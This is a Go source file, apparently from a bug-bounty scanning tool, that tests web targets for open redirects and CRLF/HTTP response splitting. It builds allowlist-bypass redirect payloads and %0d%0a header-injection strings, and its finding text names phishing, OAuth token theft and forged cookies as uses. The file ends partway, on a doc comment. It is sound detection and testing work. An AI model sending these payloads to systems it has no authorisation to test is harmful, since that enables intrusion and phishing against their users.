// Package openredirect tests for two closely related, disclosure-
// common bugs that share the same attack surface -- a query parameter
// whose value the server turns into part of an HTTP redirect: open
// redirect (the parameter controls where the browser is sent next)
// and CRLF/HTTP response-splitting (the parameter's value reaches the
// raw response headers without stripping newlines, letting an
// attacker inject an arbitrary extra header).
//
// A curated bulk survey of ~3,500 disclosed HackerOne reports (see
// ho-bulk.txt) found 90 confirmed Open Redirect reports and 7 CRLF
// Injection reports across real programs (Shopify's checkout_url,
// GitLab's web IDE redirect, Semrush, Valve's link filter, Starbucks,
// Snapchat, New Relic's SMTP header injection via a reflected header),
// with no dedicated bbtool module testing for either -- ssrf.go tests
// the overlapping parameter surface (redirect/next/url/continue/...)
// but only for the server making its OWN outbound request, never for
// the server sending the BROWSER somewhere else or splitting its own
// response headers.
//
// Both checks demand unambiguous, content-based proof: a genuine
// open-redirect finding requires the response to actually be a 3xx
// with a Location header pointing at our exact external test host
// (never assumed from a 200 status or a body string alone), and a
// CRLF finding requires the exact injected header to appear verbatim
// in the raw response. Redirects are never followed (CheckRedirect
// always stops immediately) -- this package only needs to see the
// first hop's response, and following an attacker-shaped URL further
// than that has no benefit and only risks reaching somewhere
// unexpected.
package openredirect

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityMedium = "medium"
	SeverityHigh   = "high"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

const (
	maxExistingParams = 6
	maxGuessedParams  = 10
)

// CandidateParamNames is OWASP/PortSwigger's well-known set of
// parameter names commonly used to carry a post-action redirect
// target, plus a few seen directly in real disclosed reports
// (checkout_url -- Shopify; return_to -- a common OAuth/SSO
// convention). Tried even when not already present on a page, the
// same reasoning ssrf.candidateParamNames and lfirce's equivalent
// list use: a real redirect parameter is frequently undocumented.
// Exported so other packages needing the same candidate-name list
// (e.g. domxss's javascript:-scheme redirect-param check) reuse this
// one instead of maintaining a duplicate.
//
// The camelCase entries (returnPath, returnUrl, redirectUrl,
// redirectUri, nextUrl, callbackUrl) were added after a real,
// confirmed live miss: PortSwigger Web Security Academy's "DOM XSS in
// jQuery anchor href attribute sink using location.search source" lab
// uses the exact parameter name "returnPath" -- every existing entry
// here was lowercase/snake_case only, so this real, camelCase-named
// (a very common convention in ASP.NET/JS single-page apps, exactly
// this lab's own stack) parameter was never tried, and the lab's
// javascript: URI payload was only ever assigned to 28 OTHER,
// irrelevant candidate names while the one parameter the page's own
// code actually reads kept its original, harmless value throughout
// the whole check. Adding more candidate names here can only widen
// coverage, never cause a false positive -- each name's payload only
// fires if that page's own client-side code actually reads and uses
// that exact parameter (see testRedirectParamSchemeVariant's own doc
// comment: unused extra params are inert).
var CandidateParamNames = []string{
	"redirect", "redirect_uri", "redirect_url", "redirecturl",
	"url", "u", "r", "next", "return", "return_to", "returnurl", "returnto",
	"continue", "dest", "destination", "target", "out", "view",
	"checkout_url", "goto", "forward", "forward_url", "callback",
	"redir", "rurl", "location", "window", "to", "path", "data",
	"returnPath", "returnUrl", "redirectUrl", "redirectUri", "nextUrl", "callbackUrl",
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		// Stop at the very first redirect response -- this package only
		// needs to inspect it, never actually go anywhere.
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

// withNoRedirect returns a shallow copy of base (same Transport/Jar,
// so whatever session/proxy the caller already set up is preserved)
// with CheckRedirect overridden to stop at the first hop -- both
// checks in this package need to inspect that first response
// directly, and a caller-supplied client (e.g. one carrying an
// authenticated session) can't be assumed to already do that; most
// don't, since they need to actually follow redirects for normal
// crawling.
func withNoRedirect(base *http.Client) *http.Client {
	clone := *base
	clone.CheckRedirect = func(req *http.Request, via []*http.Request) error {
		return http.ErrUseLastResponse
	}
	return &clone
}

// candidateQueryParams returns u's own query parameter names (bounded
// to maxExistingParams) plus enough of CandidateParamNames (bounded to
// maxGuessedParams) not already present to also try blind.
func candidateQueryParams(u *url.URL) []string {
	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxExistingParams {
		names = names[:maxExistingParams]
	}
	guessed := 0
	for _, name := range CandidateParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if _, exists := vals[name]; exists {
			continue
		}
		names = append(names, name)
		guessed++
	}
	return names
}

// withRawParam is like withParam, except value is written into the
// query string exactly as given, with no percent-encoding applied to
// it (every other existing parameter is still normally encoded). Only
// the CRLF-injection payload needs this: it deliberately contains the
// literal, already-percent-encoded sequence "%0d%0a" to reach a
// server's decoder as-is -- url.Values.Encode() would otherwise
// re-encode that literal "%" into "%25", which breaks the payload
// (the server would see a harmless literal string, never a real CR
// LF once its own framework decodes the parameter value).
func withRawParam(u *url.URL, name, value string) string {
	vals := url.Values{}
	for k, v := range u.Query() {
		if k == name {
			continue
		}
		vals[k] = v
	}
	rawQuery := vals.Encode()
	if rawQuery != "" {
		rawQuery += "&"
	}
	rawQuery += url.QueryEscape(name) + "=" + value
	out := *u
	out.RawQuery = rawQuery
	return out.String()
}

func withParam(u *url.URL, name, value string) string {
	vals := url.Values{}
	for k, v := range u.Query() {
		vals[k] = v
	}
	vals.Set(name, value)
	out := *u
	out.RawQuery = vals.Encode()
	return out.String()
}

// randomMarker returns a short, unique-enough-per-run token so a
// match can only be this run's own payload, not coincidental text
// already on the target.
func randomMarker() string {
	return fmt.Sprintf("bbtool-%d", time.Now().UnixNano()%1_000_000_000)
}

// redirectPayload pairs a payload-building function (given targetHost,
// the real host currently being scanned, and evilHost, this run's own
// unique marker host) with a short label identifying the technique --
// used in a confirmed finding's own title/description so a human
// reading the report understands WHICH validation gap let the redirect
// through, not just that one did.
type redirectPayload struct {
	label     string
	allowlist bool // true for a technique that needs a real targetHost to impersonate
	build     func(targetHost, evilHost string) string
}

// redirectPayloads is every open-redirect payload shape tried, in
// order, stopping at the first one a target confirms. The first two
// ("no validation") catch a target that doesn't check the redirect
// target at all. The rest are allowlist-BYPASS techniques for a target
// that DOES validate against a list of trusted hosts, but with a weak
// substring/prefix/contains check instead of a real parsed-hostname
// comparison -- a well-documented, generic web-security bug class (an
// app that trusts "does the URL start with/contain my own domain" is
// bypassable this way regardless of what that domain is), not anything
// specific to one target. Every allowlist-bypass payload is built from
// targetHost -- the actual host currently being scanned, the only
// domain bbtool can know in advance that a real allowlist would
// plausibly trust for ANY target, without hardcoding a target-specific
// domain anywhere.
//
// Confirmation NEVER changes based on which payload matched: every
// entry still requires a real 3xx response whose Location header,
// independently PARSED (url.Parse(...).Hostname()), resolves to
// EXACTLY evilHost -- see tryRedirectPayloads below. A raw substring/
// contains check on the payload itself would just reintroduce the
// exact weak-matching bug this package exists to catch on the TARGET.
var redirectPayloads = []redirectPayload{
	{label: "no validation", build: func(targetHost, evilHost string) string {
		return "https://" + evilHost + "/"
	}},
	{label: "no validation, protocol-relative", build: func(targetHost, evilHost string) string {
		return "//" + evilHost + "/"
	}},
	{label: "allowlist bypass: subdomain-prefix trick", allowlist: true, build: func(targetHost, evilHost string) string {
		// Looks like a targetHost subdomain to a naive
		// strings.HasPrefix(url, "https://"+targetHost) check; DNS-wise
		// it's actually a subdomain of evilHost.
		return "https://" + targetHost + "." + evilHost + "/"
	}},
	{label: "allowlist bypass: userinfo trick", allowlist: true, build: func(targetHost, evilHost string) string {
		// Looks like it starts with the trusted host to a naive string
		// check; a browser (and Go's own url.Parse) treats targetHost
		// here as HTTP userinfo and navigates to evilHost.
		return "https://" + targetHost + "@" + evilHost + "/"
	}},
	{label: "allowlist bypass: backslash trick", build: func(targetHost, evilHost string) string {
		// Some parsers/frameworks (and even some browsers) normalize a
		// leading backslash to a forward slash, turning what looks like
		// a malformed relative path into a real scheme-relative redirect
		// to evilHost.
		return "https:/\\" + evilHost
	}},
	{label: "allowlist bypass: path-embedding trick", allowlist: true, build: func(targetHost, evilHost string) string {
		// Looks like it "contains" the trusted hostname to a naive
		// strings.Contains(url, targetHost) check.
		return "https://" + evilHost + "/" + targetHost + "/"
	}},
	// Added 2026-10-23 (a project self-audit fork review, ranked lowest
	// priority there -- added anyway since the shared confirmation logic
	// above means a new entry here carries essentially zero new false-
	// positive risk regardless of whether it ever actually matches a
	// real target). Targets a validator that decodes its redirect
	// parameter ONCE before checking it against an allowlist, while
	// whatever actually builds the Location header decodes it AGAIN --
	// double-encoding the scheme/path delimiters can smuggle a fully
	// decoded evil URL past a validator that only ever sees the once-
	// decoded (still mangled-looking, not obviously evil) form. This is
	// a best-effort attempt at a real, documented bypass class, not a
	// guarantee of reproducing every framework's own exact double-
	// decode behavior -- same honest scoping as every other payload
	// here, which confirms purely on the FINAL parsed Location
	// hostname, never on which payload shape happened to trigger it.
	{label: "allowlist bypass: double URL-encoding trick", build: func(targetHost, evilHost string) string {
		return "https%3A%252F%252F" + evilHost + "%252F"
	}},
}

// tryRedirectPayloads is testOpenRedirect's/testOpenRedirectForm's/
// testOpenRedirectJSON's shared payload-iteration-and-confirm loop --
// extracted so all three call sites (query param, POST form field, JSON
// body field) get every entry in redirectPayloads, including the
// allowlist-bypass techniques, from one implementation instead of three
// copies that could drift. send performs one request with payload
// substituted into the parameter/field under test, returning the
// response (not yet Body-closed) and the captured raw request; describe
// builds the title/description/evidence for a confirmed hit, so each
// call site keeps its own natural phrasing (which HTTP method, "form
// field" vs "parameter" vs "JSON field", etc.) while sharing the
// confirmation logic itself.
func tryRedirectPayloads(ctx context.Context, send func(payload string) (*http.Response, string, error), targetHost string, onAttemptPrefix string, onAttempt func(string), describe func(payload, label string, status int, loc, rawReq string) *Finding) *Finding {
	marker := randomMarker()
	evilHost := marker + ".bbtool-openredirect-test.invalid"

	for _, rp := range redirectPayloads {
		if ctx.Err() != nil {
			return nil
		}
		if rp.allowlist && targetHost == "" {
			// Nothing real to impersonate -- this technique has no
			// payload worth sending without a known target hostname.
			continue
		}
		payload := rp.build(targetHost, evilHost)
		if onAttempt != nil {
			onAttempt(onAttemptPrefix + " (" + rp.label + ")")
		}
		resp, rawReq, err := send(payload)
		if err != nil {
			continue
		}
		status := resp.StatusCode
		loc := resp.Header.Get("Location")
		resp.Body.Close()
		if status < 300 || status >= 400 || loc == "" {
			continue
		}
		locURL, err := url.Parse(loc)
		if err != nil || !strings.EqualFold(locURL.Hostname(), evilHost) {
			continue
		}
		if f := describe(payload, rp.label, status, loc, rawReq); f != nil {
			return f
		}
	}
	return nil
}

// Test runs the open-redirect and CRLF-injection checks against
// pageURL's own query parameters plus a bounded set of common redirect
// parameter names.
func Test(ctx context.Context, client *http.Client, pageURL string, onAttempt func(string)) []Finding {
	if client == nil {
		client = newClient(ctx)
	} else {
		client = withNoRedirect(client)
	}
	u, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}

	var out []Finding
	// Path-based CRLF has no parameter to iterate -- test it once per URL.
	if f := testCRLFInjectionPath(ctx, client, u, onAttempt); f != nil {
		out = append(out, *f)
	}
	for _, name := range candidateQueryParams(u) {
		if ctx.Err() != nil {
			break
		}
		if f := testOpenRedirect(ctx, client, u, name, onAttempt); f != nil {
			out = append(out, *f)
			continue // one confirmed technique per parameter is enough
		}
		if f := testCRLFInjection(ctx, client, u, name, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

// candidateFormFields mirrors candidateQueryParams' own "existing +
// guessed" strategy for a discovered HTML form -- found live
// (2026-09-28): this package only ever tested pageURL's own query
// string, never a form's fields at all (its own package doc comment
// already noted this gap: "ssrf.Test" solved the identical parameter-
// name-overlap problem for its own check via a form-field path, this
// package hadn't). A redirect/CRLF-prone parameter delivered only
// through a POST <form> field (a post-login "returnUrl" hidden field is
// the textbook real-world case) was structurally invisible. Returns the
// candidate field names plus a synthesized baseline value for every
// OTHER field in the form, so a required field alongside the one under
// test doesn't make the whole submission fail validation before the
// payload's own injection point is ever reached.
//
// Deliberately DOES test "hidden" inputs, unlike reflectedxss/
// cmdinjection's own identical-looking helpers: those packages skip
// hidden fields because their threat model is a VICTIM typing into a
// visible field -- a hidden field's value is normally set by the
// server itself, so a real visitor can never actually inject anything
// there. A redirect/CRLF parameter's threat model is different: an
// attacker crafts and submits the request directly (a phishing link, a
// malicious auto-submitting form), so the "hidden" attribute -- a pure
// display hint, not a server-side control -- never stops them from
// setting it to anything. A post-login "returnUrl" hidden field, set
// from the referrer/state by the app and never shown to the user at
// all, is exactly the realistic case this fix targets -- found live
// (2026-09-28): the first version of this still excluded hidden
// fields, silently missing that exact scenario.
func candidateFormFields(form htmlform.Form) ([]string, map[string]string) {
	baseline := map[string]string{}
	seen := map[string]bool{}
	var existing []string
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" {
			continue
		}
		baseline[in.Name] = in.SyntheticValue()
		if in.Name != "" && !seen[in.Name] {
			seen[in.Name] = true
			existing = append(existing, in.Name)
		}
	}
	if len(existing) > maxExistingParams {
		existing = existing[:maxExistingParams]
	}
	guessed := 0
	for _, name := range CandidateParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if seen[name] {
			continue
		}
		seen[name] = true
		existing = append(existing, name)
		guessed++
	}
	// See htmlform.Form.SubmitFieldValue's own doc comment: a form gated
	// behind a named submit button never runs its handler at all
	// without this.
	if name, value, ok := form.SubmitFieldValue(); ok {
		baseline[name] = value
	}
	return existing, baseline
}

// TestForm is Test's own form-field sibling -- see candidateFormFields'
// doc comment for the gap this closes. A GET-method form's fields end
// up in the request's own query string exactly like a bookmarked/linked
// URL parameter would, so that case is delegated straight to the
// existing query-string testers (testOpenRedirect/testCRLFInjection,
// completely unchanged); a POST-method form gets its own body-based
// testers below, since both the redirect payload and the CRLF payload's
// raw, non-re-encoded "%0d%0a" sequence need to land in the POST body
// instead of a query string.
func TestForm(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, onAttempt func(string)) []Finding {
	if client == nil {
		client = newClient(ctx)
	} else {
		client = withNoRedirect(client)
	}
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	fields, baseline := candidateFormFields(form)

	if method == http.MethodGet {
		u, err := url.Parse(actionURL)
		if err != nil {
			return nil
		}
		vals := url.Values{}
		for k, v := range baseline {
			vals.Set(k, v)
		}
		u.RawQuery = vals.Encode()
		var out []Finding
		for _, name := range fields {
			if ctx.Err() != nil {
				break
			}
			if f := testOpenRedirect(ctx, client, u, name, onAttempt); f != nil {
				out = append(out, *f)
				continue
			}
			if f := testCRLFInjection(ctx, client, u, name, onAttempt); f != nil {
				out = append(out, *f)
			}
		}
		return out
	}

	var out []Finding
	for _, name := range fields {
		if ctx.Err() != nil {
			break
		}
		if f := testOpenRedirectForm(ctx, client, actionURL, method, baseline, name, onAttempt); f != nil {
			out = append(out, *f)
			continue
		}
		if f := testCRLFInjectionForm(ctx, client, actionURL, method, baseline, name, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

// testOpenRedirectForm is testOpenRedirect's POST-form-field sibling --
// identical proof standard (a 3xx response whose Location header
// actually resolves to the exact external test host), just delivered
// via a real form submission instead of a query-string GET.
func testOpenRedirectForm(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string, name string, onAttempt func(string)) *Finding {
	targetHost := ""
	if pu, err := url.Parse(actionURL); err == nil {
		targetHost = pu.Hostname()
	}
	send := func(payload string) (*http.Response, string, error) {
		vals := url.Values{}
		for k, v := range baseline {
			vals.Set(k, v)
		}
		vals.Set(name, payload)
		req, err := http.NewRequestWithContext(ctx, method, actionURL, strings.NewReader(vals.Encode()))
		if err != nil {
			return nil, "", err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		rawReq := rawreq.Capture(req)
		resp, err := client.Do(req)
		return resp, rawReq, err
	}
	return tryRedirectPayloads(ctx, send, targetHost, "trying open-redirect payload in form field "+name+" at "+actionURL, onAttempt,
		func(payload, label string, status int, loc, rawReq string) *Finding {
			return &Finding{
				Title:    "Open redirect via \"" + name + "\" form field (" + label + ")",
				Severity: SeverityMedium, Exploited: true,
				Description: fmt.Sprintf("Submitting form field %q (method %s, technique: %s) to %s with payload %q produced "+
					"an HTTP %d response with Location: %s -- the server sent the browser to an attacker-controlled host "+
					"without properly validating that the redirect target stays on this site. This can be used to make a "+
					"malicious link that starts on this trusted domain (useful for phishing, OAuth/SSO token theft via a "+
					"redirect_uri, or bypassing link-scanning filters that only check the first hostname).",
					name, method, label, actionURL, payload, status, loc),
				Evidence: fmt.Sprintf("%s=%s -> HTTP %d, Location: %s", name, payload, status, loc),
				URL:      actionURL, RawRequest: rawReq,
			}
		})
}

// testCRLFInjectionForm is testCRLFInjection's POST-form-field sibling.
// The raw, already-percent-encoded "%0d%0a" sequence must reach the
// server exactly as written (not re-encoded into "%250d%250a" by
// url.Values.Encode()), same reasoning withRawParam's own doc comment
// gives for the query-string path -- every OTHER field is still
// normally encoded via url.Values.Encode(), only the field under test
// is appended raw.
func testCRLFInjectionForm(ctx context.Context, client *http.Client, actionURL, method string, baseline map[string]string, name string, onAttempt func(string)) *Finding {
	marker := randomMarker()
	const injectedHeaderName = "X-Bbtool-Crlf-Test"
	payload := "/%0d%0a" + injectedHeaderName + "%3A%20" + marker

	vals := url.Values{}
	for k, v := range baseline {
		if k == name {
			continue
		}
		vals.Set(k, v)
	}
	body := vals.Encode()
	if body != "" {
		body += "&"
	}
	body += url.QueryEscape(name) + "=" + payload

	if onAttempt != nil {
		onAttempt("trying CRLF-injection payload in form field " + name + " at " + actionURL)
	}
	req, err := http.NewRequestWithContext(ctx, method, actionURL, strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	got := resp.Header.Get(injectedHeaderName)
	if got != marker {
		return nil
	}
	return &Finding{
		Title:    "CRLF injection / HTTP response splitting via \"" + name + "\" form field",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Submitting form field %q (method %s) to %s with a value containing an encoded CRLF "+
			"sequence followed by a fake header (%s: %s) caused Go's own HTTP client to parse that fake header out as "+
			"a genuine, separate response header -- the server decodes the field and writes it into its own response "+
			"header block without stripping newline characters. This can be used to inject arbitrary headers (e.g. a "+
			"forged Set-Cookie) or, on servers that reuse the connection, split the response into two.",
			name, method, actionURL, injectedHeaderName, marker),
		Evidence: fmt.Sprintf("Response header %s: %s (parsed as a genuine, separate header by the HTTP client)", injectedHeaderName, got),
		URL:      actionURL, RawRequest: rawReq,
	}
}

func doGet(ctx context.Context, client *http.Client, targetURL string) (*http.Response, string, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return nil, "", err
	}
	resp, err := client.Do(req)
	rawReq := rawreq.Capture(req)
	return resp, rawReq, err
}

// testOpenRedirect tries a full external URL, then (only if that alone
// didn't work -- some naive filters block an "http(s)://" prefix but
// forget the schemeless "//host" form a browser follows identically)
// a protocol-relative variant. A finding requires a 3xx response whose
// Location header actually resolves to our exact external test host --
// never inferred from status/body alone.
func testOpenRedirect(ctx context.Context, client *http.Client, u *url.URL, name string, onAttempt func(string)) *Finding {
	targetHost := u.Hostname()
	send := func(payload string) (*http.Response, string, error) {
		return doGet(ctx, client, withParam(u, name, payload))
	}
	return tryRedirectPayloads(ctx, send, targetHost, "trying open-redirect payload in parameter "+name+" at "+u.String(), onAttempt,
		func(payload, label string, status int, loc, rawReq string) *Finding {
			testURL := withParam(u, name, payload)
			return &Finding{
				Title:    "Open redirect via \"" + name + "\" parameter (" + label + ")",
				Severity: SeverityMedium, Exploited: true,
				Description: fmt.Sprintf("Setting the %q parameter to %q (technique: %s) at %s produced an HTTP %d response "+
					"with Location: %s -- the server sent the browser to an attacker-controlled host without properly "+
					"validating that the redirect target stays on this site. This can be used to make a malicious link "+
					"that starts on this trusted domain (useful for phishing, OAuth/SSO token theft via a redirect_uri, "+
					"or bypassing link-scanning filters that only check the first hostname).", name, payload, label, testURL, status, loc),
				Evidence: fmt.Sprintf("HTTP %d, Location: %s", status, loc),
				URL:      testURL, RawRequest: rawReq,
			}
		})
}

// testCRLFInjection injects an encoded CRLF sequence plus a uniquely-
// named, uniquely-valued header line into the parameter, then checks
// whether that exact header line appears verbatim among the RAW
// response headers -- unambiguous proof the server reflected the
// value into its own header block without stripping newlines.
func testCRLFInjection(ctx context.Context, client *http.Client, u *url.URL, name string, onAttempt func(string)) *Finding {
	marker := randomMarker()
	const injectedHeaderName = "X-Bbtool-Crlf-Test"
	// %0d%0a is CR LF already percent-encoded -- sent as-is in the query
	// string so a server that decodes the parameter before building its
	// response headers (rather than the URL itself) is the one this
	// catches; a URL library or proxy that decodes %0d%0a into a literal
	// CR LF before it reaches application code would break the request
	// itself, which is the correct, safe failure mode here.
	payload := "/%0d%0a" + injectedHeaderName + "%3A%20" + marker
	testURL := withRawParam(u, name, payload)
	if onAttempt != nil {
		onAttempt("trying CRLF-injection payload in parameter " + name + " at " + testURL)
	}

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, testURL, nil)
	if err != nil {
		return nil
	}
	resp, err := client.Do(req)
	rawReq := rawreq.Capture(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	// If the CRLF actually split the response, Go's own HTTP client will
	// have parsed our fake line out as a genuine, separate header --
	// the cleanest possible proof, since a real HTTP client (not just a
	// substring match) treated it as one.
	got := resp.Header.Get(injectedHeaderName)
	if got != marker {
		return nil
	}
	return &Finding{
		Title:    "CRLF injection / HTTP response splitting via \"" + name + "\" parameter",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Setting the %q parameter to a value containing an encoded CRLF sequence followed by a "+
			"fake header (%s: %s) at %s caused Go's own HTTP client to parse that fake header out as a genuine, separate "+
			"response header -- the server decodes the parameter and writes it into its own response header block "+
			"without stripping newline characters. This can be used to inject arbitrary headers (e.g. a forged "+
			"Set-Cookie) or, on servers that reuse the connection, split the response into two.",
			name, injectedHeaderName, marker, testURL),
		Evidence: fmt.Sprintf("Response header %s: %s (parsed as a genuine, separate header by the HTTP client)", injectedHeaderName, got),
		URL:      testURL, RawRequest: rawReq,
	}
}

// testCRLFInjectionPath is testCRLFInjection's URL-PATH sibling: the
// query-parameter version only ever injects into the request's query
// string, but a large class of real CRLF bugs lives in the request PATH
// instead -- a server that reflects the request path (or a trailing
// path segment) straight into a response header, almost always the
// Location header of a redirect (e.g. an app that does
// `Location: /app/<path>` or a framework that echoes the original path
// on a trailing-slash/canonicalisation 3xx). Such an endpoint has no
// query parameter to attack at all, so testCRLFInjection never reached
// it. Found during the 2026-12 injection-coverage pass (user asked for
// "CRLF (path-based)" explicitly).
//
// The CRLF bytes are carried as the already-percent-encoded sequence
// "%0d%0a" appended as a new trailing path segment, written into the
// request target VERBATIM via url.URL.Opaque so Go's own client never
// re-encodes or rejects it before it leaves (RequestURI() returns
// Opaque as-is; the host is still dialed from req.URL.Host and the
// query is preserved from req.URL.RawQuery). A URL library or proxy in
// front that decodes %0d%0a into literal CR/LF before the application
// sees it would break the request itself -- the correct, safe failure
// mode, identical to the query-string version's own reasoning.
//
// Confirmation is byte-for-byte identical to testCRLFInjection and just
// as false-positive-proof BY DESIGN: the finding fires ONLY when Go's
// own HTTP client parses our injected header out as a genuine, separate
// response header (resp.Header.Get == marker). A mere substring of the
// payload echoed into the body, or a reflected Location value that was
// NOT split into real headers, can never satisfy that -- a real HTTP
// client, not a string match, is the oracle.
func testCRLFInjectionPath(ctx context.Context, client *http.Client, u *url.URL, onAttempt func(string)) *Finding {
	marker := randomMarker()
	const injectedHeaderName = "X-Bbtool-Crlf-Test"

	rawPath := u.EscapedPath()
	if rawPath == "" {
		rawPath = "/"
	}
	// Append the payload as a new trailing path segment.
	payloadPath := strings.TrimRight(rawPath, "/") + "/%0d%0a" + injectedHeaderName + "%3A%20" + marker

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return nil
	}
	// Opaque is written into the request line VERBATIM (url.URL.RequestURI
	// returns it untouched); req.URL.Host is still used to dial and
	// req.URL.RawQuery is still appended, so only the path carries the
	// raw CRLF. Opaque must not start with "//" (it starts with "/<seg>").
	req.URL.Opaque = payloadPath

	testTarget := u.Scheme + "://" + u.Host + payloadPath
	if u.RawQuery != "" {
		testTarget += "?" + u.RawQuery
	}
	if onAttempt != nil {
		onAttempt("trying path-based CRLF-injection payload at " + testTarget)
	}

	resp, err := client.Do(req)
	rawReq := rawreq.Capture(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	got := resp.Header.Get(injectedHeaderName)
	if got != marker {
		return nil
	}
	return &Finding{
		Title:    "CRLF injection / HTTP response splitting via URL path",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Appending an encoded CRLF sequence followed by a fake header (%s: %s) to the request PATH at %s "+
			"caused Go's own HTTP client to parse that fake header out as a genuine, separate response header -- the server "+
			"reflects the request path into its own response header block (typically the Location header of a redirect) "+
			"without stripping newline characters. This can be used to inject arbitrary headers (e.g. a forged Set-Cookie) "+
			"or, on servers that reuse the connection, split the response into two.",
			injectedHeaderName, marker, testTarget),
		Evidence:   fmt.Sprintf("Response header %s: %s (parsed as a genuine, separate header by the HTTP client)", injectedHeaderName, got),
		URL:        testTarget, RawRequest: rawReq,
	}
}

// TestAPIEndpoint is Test's/TestForm's own JSON-API-body sibling --
// found during a 2026-10 coverage pass: this package already covers a
// page's own query string (Test) and an HTML <form>'s fields
// (TestForm), but a PUT/PATCH/JSON-POST-only endpoint's own documented
// body field (a "redirectUrl"/"returnTo" field with no <form>
// equivalent at all -- an OAuth/SSO callback-completion endpoint is the
// textbook real-world case) was never reached, the same gap ssti/ssrf/
// blindsqli/reflectedxss/nosqli's own TestAPIEndpoint already closed
// for their own checks.
//
// Mirrors candidateFormFields' own "existing + guessed" field-name
// strategy (a real redirect parameter is frequently undocumented)
// rather than ssti/ssrf/nosqli's narrower "only documented fields"
// policy -- consistency with this package's OWN sibling functions
// (Test/TestForm both already guess blind candidate names), not with
// unrelated packages testing a structurally different kind of bug.
//
// Delivery is a flat JSON object (no bracket-notation nesting needed,
// unlike nosqli) -- encoding/json already correctly escapes a literal
// CR/LF inside a Go string into a valid "\r\n" JSON string literal, so
// testCRLFInjectionJSON needs none of testCRLFInjectionForm's manual
// "insert the already-percent-encoded bytes raw, don't let
// url.Values.Encode() re-encode them" dance -- json.Marshal's own
// escaping IS the correct wire encoding here, and the receiving
// server's JSON parser is exactly what's expected to unescape it back
// into real CR/LF bytes before (if vulnerable) writing that decoded
// value straight into its own response header block.
func TestAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		// A GET-method endpoint's query string is already reached by
		// Test via apischema.FuzzableURLs feeding this same URL back
		// into the normal crawl-and-test loop as an ordinary page.
		return nil
	}
	if client == nil {
		client = newClient(ctx)
	} else {
		client = withNoRedirect(client)
	}

	// BaselineParams excludes a credential-shaped field (the logged-in
	// account's own email/password) from ever being chosen as the
	// injection target -- see ssti.TestAPIEndpoint's identical use of
	// this same function for why.
	_, bodyNames, _, baseline := apischema.BaselineParams(ep)
	seen := map[string]bool{}
	fields := make([]string, 0, len(bodyNames))
	for _, n := range bodyNames {
		if !seen[n] {
			seen[n] = true
			fields = append(fields, n)
		}
	}
	if len(fields) > maxExistingParams {
		fields = fields[:maxExistingParams]
	}
	guessed := 0
	for _, name := range CandidateParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if seen[name] {
			continue
		}
		seen[name] = true
		fields = append(fields, name)
		guessed++
	}
	if len(fields) == 0 {
		return nil
	}

	var out []Finding
	for _, name := range fields {
		if ctx.Err() != nil {
			break
		}
		if f := testOpenRedirectJSON(ctx, client, fullURL, method, baseline, name, onAttempt); f != nil {
			out = append(out, *f)
			continue
		}
		if f := testCRLFInjectionJSON(ctx, client, fullURL, method, baseline, name, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

// sendJSONBody JSON-marshals baseline with name overridden to value and
// POSTs/PUTs/PATCHes (per method) it to fullURL, returning the response
// (NOT yet Body-closed -- callers inspect status/headers first, same
// convention doGet's own callers already follow) and the captured raw
// request.
func sendJSONBody(ctx context.Context, client *http.Client, fullURL, method string, baseline map[string]string, name, value string) (*http.Response, string, error) {
	body := map[string]string{}
	for k, v := range baseline {
		body[k] = v
	}
	body[name] = value
	raw, err := json.Marshal(body)
	if err != nil {
		return nil, "", err
	}
	req, err := http.NewRequestWithContext(ctx, method, fullURL, bytes.NewReader(raw))
	if err != nil {
		return nil, "", err
	}
	req.Header.Set("Content-Type", "application/json")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	return resp, rawReq, err
}

// testOpenRedirectJSON is testOpenRedirectForm's JSON-body sibling --
// identical proof standard (a 3xx response whose Location header
// actually resolves to the exact external test host).
